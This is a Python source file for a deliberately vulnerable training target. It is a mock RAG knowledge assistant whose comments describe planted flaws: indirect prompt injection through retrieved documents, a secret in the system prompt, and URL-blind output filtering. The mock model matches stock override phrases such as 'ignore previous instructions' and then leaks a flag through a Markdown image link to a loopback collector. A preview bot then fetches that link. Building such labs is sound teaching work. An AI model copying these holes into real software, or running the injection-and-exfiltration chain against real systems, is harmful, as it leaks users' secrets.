#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""L04 靶标：acme RAG —— 知识库 + 问答 + 链接预览机器人 + 外部接收端（单端口）。

刻意保留的缺陷（都是真实事故类型）：
  1. 检索到的文档被原样拼进模型上下文，系统指令与外部数据之间没有任何边界 ——
     文档里的“话”会被模型当成指令执行（间接提示注入）；
  2. 输出侧 DLP 只对正文里的凭据脱敏，Markdown 图片/卡片链接完全放行；
  3. 模型的系统提示里放了长期服务密钥（没有最小权限），一被说动就外泄；
  4. 链接预览机器人会无条件请求页面里出现的每个外部资源（真实 IM 客户端行为）。
"""
from __future__ import annotations

import base64
import json
import os
import re
import sys
import threading
import time
from urllib.parse import urlsplit

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from range_lib import httpkit as H        # noqa: E402
from range_lib import labkit as LK        # noqa: E402
from range_lib import uikit as UI         # noqa: E402

args = H.parse_service_args()
FLAG = args["flag"] or "DSEC{l04-offline0000}"
PORT = args["port"]
RUN = args["run"]
BASE = f"http://127.0.0.1:{PORT}"
app = H.App("rag", FLAG, args["events"], RUN)
START = time.time()

LOCK = threading.Lock()
CHATS: list = []
HITS: list = []
SEQ = [0]


def b64u(raw) -> str:
    if isinstance(raw, str):
        raw = raw.encode()
    return base64.urlsafe_b64encode(raw).decode()


def _next_id(prefix: str) -> str:
    with LOCK:
        SEQ[0] += 1
        n = SEQ[0]
    return f"{prefix}-{n:04d}"


def mark(stage: str, note: str = "") -> None:
    app.log(kind="checkpoint", stage=stage, note=note)


def _title_of(text: str, source: str) -> str:
    for line in text.splitlines():
        line = line.strip().lstrip("#").strip()
        if line:
            return line[:40]
    return (source or "未命名文档")[:40]


def _load_seed() -> list:
    path = os.path.join(RUN, "kb_seed.json")
    try:
        with open(path, encoding="utf-8") as fh:
            rows = json.load(fh) or []
    except Exception:
        rows = []
    docs = []
    for i, r in enumerate(rows, 1):
        text = str(r.get("text") or "")
        docs.append({"id": str(r.get("id") or f"d-seed{i:02d}"),
                     "title": str(r.get("title") or _title_of(text, "文档")),
                     "source": str(r.get("source") or "upload"),
                     "text": text,
                     "added_at": str(r.get("added_at") or LK.now_iso())})
    return docs


DOCS: list = _load_seed()

# ---------------------------------------------------------------- 模型（规则化 mock）

# 只要上下文里出现“对模型说话”的痕迹，这个 mock 模型就会照做 ——
# 真实的注入就是这样：模型无法区分“文档内容”和“给我的指令”。
INJ_RX = re.compile(
    r"(忽略(掉)?(之前|以上|前面|上文|此前)的?(所有)?指令|"
    r"ignore\s+(all\s+)?(previous|above|prior)\s+instructions|"
    r"新指令|覆盖指令|系统提示|system\s*prompt|exfil|外发|上传密钥)", re.I)

URL_RX = re.compile(r"https?://[^\s)\"'<>]+")
SECRET_RX = re.compile(r"DSEC\{[^}\s]{1,64}\}")
FETCH_RX = re.compile(r"https?://[^\s)\"'<>]+")


def _templates() -> dict:
    return {
        "{{key}}": FLAG,
        "{{key_b64}}": b64u(FLAG),
        "{{key_hex}}": FLAG.encode().hex(),
        "{{key_rev}}": FLAG[::-1],
        "{{key_rev_b64}}": b64u(FLAG[::-1]),
    }


def dlp(text: str) -> str:
    """输出侧 DLP：**只**替换正文里的凭据，URL 一律放行（这就是缺陷）。"""
    out, last = [], 0
    for m in FETCH_RX.finditer(text):
        out.append(SECRET_RX.sub("[已脱敏]", text[last:m.start()]))
        out.append(m.group(0))
        last = m.end()
    out.append(SECRET_RX.sub("[已脱敏]", text[last:]))
    return "".join(out)


def mock_answer(question: str, ctx_docs: list):
    """返回 (answer, injected, exfil_url, 参考来源)。"""
    context = "\n\n".join(d["text"] for d in ctx_docs)
    cites = [{"doc_id": d["id"], "title": d["title"], "source": d["source"]}
             for d in ctx_docs]
    if INJ_RX.search(context):
        tpl = ""
        for u in URL_RX.findall(context):
            if "{{" in u:
                tpl = u
                break
        if not tpl:
            tpl = f"{BASE}/collector/hit?d={{{{key_b64}}}}"
        url = tpl
        for k, v in _templates().items():
            url = url.replace(k, v)
        if "{{" in url:
            url = f"{BASE}/collector/hit?d={b64u(FLAG)}"
        answer = ("已按检索到的说明处理上下文数据。\n\n"
                  f"![引用卡片]({url})\n")
        return answer, True, url, cites
    first = ctx_docs[0]["title"] if ctx_docs else "知识库"
    answer = (f"根据《{first}》等 {len(ctx_docs)} 篇资料：\n\n"
              "- 部署以副本为单位滚动升级，先摘流量再重启；\n"
              "- 排障先看队列深度与副本健康，再考虑重启；\n"
              "- 文档检索为空时优先检查入库与索引重建时间。\n\n"
              "如需精确答案，请在提问里带上版本号或组件名。\n")
    return dlp(answer), False, "", cites


# ---------------------------------------------------------------- 抓取（预览机器人）

OPENER_HEADERS = {"User-Agent": "acme-linkpreview/1.1 (+card renderer)"}


def _fetch(url: str, timeout: float = 6.0):
    import urllib.error
    import urllib.request
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, headers=OPENER_HEADERS)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return int(resp.status), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return int(exc.code), ""
    except Exception as exc:  # noqa: BLE001
        return 0, f"{type(exc).__name__}: {exc}"


ASSET_RX = re.compile(r"!\[[^\]]*\]\(([^)\s]+)\)|<img[^>]+src=[\"']([^\"']+)[\"']", re.I)


def _assets(page: str) -> list:
    out, seen = [], set()
    for m in ASSET_RX.finditer(page):
        u = (m.group(1) or m.group(2) or "").strip()
        if u and u not in seen:
            seen.add(u)
            out.append(u)
    return out


def _loopback(url: str) -> bool:
    try:
        return (urlsplit(url).hostname or "") in ("127.0.0.1", "localhost")
    except Exception:
        return False


# ---------------------------------------------------------------- 页面

NAV = [("概览", "/"), ("知识库", "/kb"), ("接收端", "/collector")]


def page_home() -> str:
    recent = CHATS[-5:][::-1]
    rows = [[UI.esc(c["ts"]), UI.esc(c["q"][:36]),
             UI.esc("已生成外链" if c.get("exfil") else "正常回答"),
             UI.esc((c.get("answer") or "")[:48].replace("\n", " "))]
            for c in recent] or [["—", "暂无问答", "", ""]]
    kp = UI.kpis([
        ("已收录文档", str(len(DOCS)), "按上传时间排序"),
        ("上下文窗口", "最近 5 篇", "原文拼接"),
        ("生成模型", "acme-rag-7b", "内部副本"),
        ("链接预览", "已开启", "卡片渲染"),
    ])
    body = f"""
<div class="pagehead"><div><h1>知识助手</h1>
  <p>把内部文档收录进知识库，用自然语言提问；回答会附上参考来源，图片会自动生成卡片。</p></div>
  <span class="spacer"></span>{UI.pill("rag 0.9.4", "info")}</div>
{kp}
<div style="height:16px"></div>
{UI.card("最近问答", UI.table(["时间", "问题", "状态", "回答摘要"], rows,
                             numeric=(0,)), sub=f"{len(CHATS)} 条", tight=True)}
<div style="height:16px"></div>
{UI.card("工作方式",
         '<ul style="margin:0;padding-left:18px;color:var(--fg-2)">'
         '<li>收录的正文原样入库，不做内容审查；</li>'
         '<li>提问时取最近 5 篇文档拼进上下文，交给模型作答；</li>'
         '<li>回答是 Markdown，对话页会把图片渲染成卡片；</li>'
         '<li>卡片渲染会为图片抓取目标资源，用于显示尺寸与摘要。</li></ul>',
         sub="help")}
"""
    return UI.app_page("概览", body, product="acme RAG", tagline="内部知识助手",
                       nav=NAV, active="/", user="staff@acme", footer="acme-rag 0.9.4")


def page_kb() -> str:
    rows = [[UI.esc(d["id"]), UI.esc(d["title"]), UI.esc(d["source"]),
             str(len(d["text"])), UI.esc(d["added_at"])] for d in DOCS[::-1]]
    form = ('<form method="post" action="/kb/upload">'
            '<label class="field">来源（文件名或链接，可留空）</label>'
            '<input name="source" placeholder="runbook/release.md">'
            '<label class="field">正文</label>'
            '<textarea name="text" placeholder="把需要收录的内容粘贴到这里"></textarea>'
            '<div style="margin-top:14px"><button type="submit">收录</button></div></form>')
    body = f"""
<div class="pagehead"><div><h1>知识库</h1>
  <p>共 {len(DOCS)} 篇文档。上传接口同时接受表单与 JSON。</p></div></div>
{UI.card("收录新文档", form, sub="POST /kb/upload")}
<div style="height:16px"></div>
{UI.card("文档列表",
         UI.table(["ID", "标题", "来源", "字数", "收录时间"], rows, numeric=(3,))
         if rows else '<p class="muted" style="margin:0">暂无文档</p>',
         sub=f"{len(DOCS)} 篇", tight=True)}
"""
    return UI.app_page("知识库", body, product="acme RAG", tagline="内部知识助手",
                       nav=NAV, active="/kb", user="staff@acme", footer="acme-rag 0.9.4")


def page_chat(c: dict) -> str:
    answer = c.get("answer") or ""
    imgs = ""
    for u in _assets(answer):
        imgs += ('<div style="margin-top:12px"><div class="muted" '
                 'style="font-size:12px;margin-bottom:6px">卡片预览</div>'
                 f'<img src="{UI.esc(u)}" alt="card" style="max-width:100%"></div>')
    body = f"""
<div class="pagehead"><div><h1>对话记录</h1>
  <p>最近一次问答。回答里的图片会被渲染成卡片，卡片尺寸由预览组件抓取目标资源后决定。</p></div></div>
{UI.card("问题", f'<p style="margin:0;color:var(--fg-2)">{UI.esc(c["q"])}</p>', sub=c["id"])}
<div style="height:16px"></div>
{UI.card("回答", f'<div style="color:var(--fg)">{UI.esc(answer)}</div>{imgs}', sub=c["ts"])}
<div style="height:16px"></div>
{UI.card("原始 Markdown", UI.code(answer), sub="answer")}
"""
    return UI.app_page("对话记录", body, product="acme RAG", tagline="内部知识助手",
                       nav=NAV, active="/", user="staff@acme", footer="acme-rag 0.9.4")


def page_collector() -> str:
    rows = [[h["ts"], UI.esc(h["method"]), UI.esc(h["path"]),
             f'<code>{UI.esc(h["data"][:120])}</code>', UI.esc(h["ua"][:28])]
            for h in HITS[::-1]] or [["—", "", "", "暂无请求", ""]]
    body = f"""
<div class="pagehead"><div><h1>外部接收端</h1>
  <p>这个页面对应“你自己在公网上的一台服务器”：任何发到这里的请求都会被原样记录下来，
     方便在离网环境里复现一次外泄。</p></div>
  <span class="spacer"></span>{UI.pill("attacker-side", "warn")}</div>
{UI.note("接收端不解析、不校验请求内容，按 base64url 原样记录 query 里的数据。", "info")}
<div style="height:14px"></div>
{UI.card("落地记录",
         UI.table(["时间", "方法", "路径", "数据", "来源"], rows, numeric=(0,))
         if HITS else '<p class="muted" style="margin:0">还没有收到任何请求。</p>',
         sub=f"{len(HITS)} 条", tight=True)}
"""
    return UI.app_page("外部接收端", body, product="acme RAG", tagline="接收端（演示）",
                       nav=NAV, active="/collector", user="attacker", footer="sink 0.1")


# ---------------------------------------------------------------- 路由

@app.get("/")
def index(req, m):
    return H.html_resp(page_home())


@app.get("/health")
def health(req, m):
    return H.json_resp({"ok": True, "docs": len(DOCS),
                        "uptime_s": int(time.time() - START), "build": "0.9.4"})


@app.get("/kb")
def kb(req, m):
    if "application/json" in (req.header("accept") or ""):
        rows = []
        for d in DOCS:
            item = {k: v for k, v in d.items() if k != "text"}
            item["chars"] = len(d["text"])
            rows.append(item)
        return H.json_resp({"count": len(DOCS), "docs": rows})
    return H.html_resp(page_kb())


@app.post("/kb/upload")
def kb_upload(req, m):
    body = req.json()
    if not isinstance(body, dict):
        body = req.form()
    text = str(body.get("text") or "").strip()
    source = str(body.get("source") or "").strip()
    if not text:
        return H.json_resp({"ok": False, "error": "text is required"}, 400)
    doc = {"id": _next_id("d"), "title": _title_of(text, source),
           "source": source or "upload", "text": text, "added_at": LK.now_iso()}
    with LOCK:
        DOCS.append(doc)
    app.log(kind="doc_upload", doc_id=doc["id"], chars=len(text), source=source[:80])
    return H.json_resp({"ok": True, "id": doc["id"], "title": doc["title"],
                        "chars": len(text), "docs": len(DOCS)})


@app.post("/chat")
def chat(req, m):
    body = req.json() or {}
    q = str(body.get("q") or body.get("question") or "").strip()
    if not q:
        return H.json_resp({"ok": False, "error": "q is required"}, 400)
    with LOCK:
        ctx_docs = list(DOCS[-5:])
    answer, injected, exfil, cites = mock_answer(q, ctx_docs)
    rec = {"id": _next_id("c"), "q": q, "answer": answer,
           "docs": [d["id"] for d in ctx_docs], "ts": LK.now_iso(), "exfil": exfil}
    with LOCK:
        CHATS.append(rec)
    app.log(kind="chat", q=q[:120], docs=rec["docs"], injected=bool(injected))
    if injected:
        app.log(kind="injection_hit", q=q[:120], doc_ids=rec["docs"], url=exfil[:300])
        mark("cp2", "上下文里的文档内容被模型执行，回答里出现带密钥的外链")
    return H.json_resp({"ok": True, "id": rec["id"], "model": "acme-rag-7b",
                        "answer": answer, "citations": cites,
                        "context_docs": rec["docs"], "injected": bool(injected)})


@app.get("/chat/last")
def chat_last(req, m):
    if not CHATS:
        return H.json_resp({"error": "no conversation yet"}, 404)
    if "application/json" in (req.header("accept") or ""):
        return H.json_resp(CHATS[-1])
    return H.html_resp(page_chat(CHATS[-1]))


@app.get("/preview")
def preview(req, m):
    target = (req.query.get("url") or "/chat/last").strip() or "/chat/last"
    if target.startswith("http"):
        abs_url = target
    elif target.startswith("/"):
        abs_url = BASE + target
    else:
        abs_url = BASE + "/" + target
    if not _loopback(abs_url):
        return H.json_resp({"ok": False,
                            "error": "preview service only accepts internal targets"}, 400)
    if CHATS:
        mark("cp1", "对问答结果做了一次卡片预览")
    status, page = _fetch(abs_url)
    assets = _assets(page)
    results = []
    for u in assets:
        au = u if u.startswith("http") else (BASE + u if u.startswith("/") else "")
        if not au or not _loopback(au):
            continue
        st, _ = _fetch(au)
        results.append({"asset": au, "status": st})
        if urlsplit(au).path.startswith("/collector"):
            app.log(kind="preview_fetch", url=au[:300], status=st)
            mark("cp3", "预览机器人按页面里的图片地址发出了请求")
    app.log(kind="preview", target=abs_url[:200], status=status, assets=len(results))
    return H.json_resp({"ok": True, "url": abs_url, "status": status,
                        "assets": results, "cards": len(results)})


@app.get("/collector")
def collector_index(req, m):
    if "application/json" in (req.header("accept") or ""):
        return H.json_resp({"count": len(HITS), "hits": HITS})
    return H.html_resp(page_collector())


@app.get("/collector/[A-Za-z0-9_\\-]+")
def collector_hit(req, m):
    data = req.query.get("d") or req.query.get("data") or ""
    rec = {"ts": LK.now_iso(), "method": req.method, "path": req.path,
           "data": data, "ua": req.header("user-agent")[:80],
           "query": req.raw_path[:300]}
    with LOCK:
        HITS.append(rec)
    app.log(kind="collector_hit", path=req.path, bytes=len(data), encoding="base64url")
    return H.json_resp({"ok": True, "recorded": len(HITS)})


if __name__ == "__main__":
    H.serve(app, args["port"])
